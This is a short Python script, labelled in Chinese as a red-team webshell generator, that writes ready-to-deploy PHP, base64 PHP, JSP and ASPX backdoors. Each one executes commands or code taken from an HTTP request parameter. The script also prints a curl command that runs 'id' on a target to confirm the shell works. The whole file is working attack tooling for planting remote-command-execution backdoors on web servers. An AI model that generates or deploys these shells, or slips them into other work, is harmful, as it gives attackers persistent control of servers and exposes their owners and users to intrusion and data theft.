#!/usr/bin/env python3
"""红队 webshell 生成器。用法: python3 webshell_gen.py <php|jsp|aspx> <KEY> [OUT]"""
import sys, os

TEMPLATES = {
    "php": '<?php @eval($_POST["{k}"]); ?>\n',
    "php_b64": '<?php $p=base64_decode($_POST["{k}"]); @eval($p); ?>\n',
    "jsp": '><% if(request.getParameter("{k}")!=null){ java.io.InputStream in = Runtime.getRuntime().exec(request.getParameter("{k}")).getInputStream(); int a=-1; byte[] b=new byte[2048]; out.print("<pre>"); while((a=in.read(b))!=-1){ out.println(new String(b,0,a)); } out.print("</pre>"); } %>\n',
    "aspx": '<%@ Page Language="C#" %><% if(Request["{k}"]!=null){ System.Diagnostics.Process.Start("cmd.exe","/c "+Request["{k}"]); } %>\n',
}

def main():
    if len(sys.argv) < 3:
        print("usage: python3 webshell_gen.py <php|php_b64|jsp|aspx> <KEY> [OUT]")
        return 2
    lang, key = sys.argv[1], sys.argv[2]
    if lang not in TEMPLATES:
        print("unsupported lang:", lang); return 2
    out = sys.argv[3] if len(sys.argv) > 3 else f"shell.{'jsp' if 'jsp' in lang else ('aspx' if lang=='aspx' else 'php')}"
    with open(out, "w", encoding="utf-8") as f:
        f.write(TEMPLATES[lang].format(k=key))
    print(f"[+] wrote {out} size={os.path.getsize(out)} key={key}")
    print("    verify: curl -s -X POST -d '%s=id' http://{{TARGET}}/%s" % (key, os.path.basename(out)))
    return 0

if __name__ == "__main__":
    sys.exit(main())
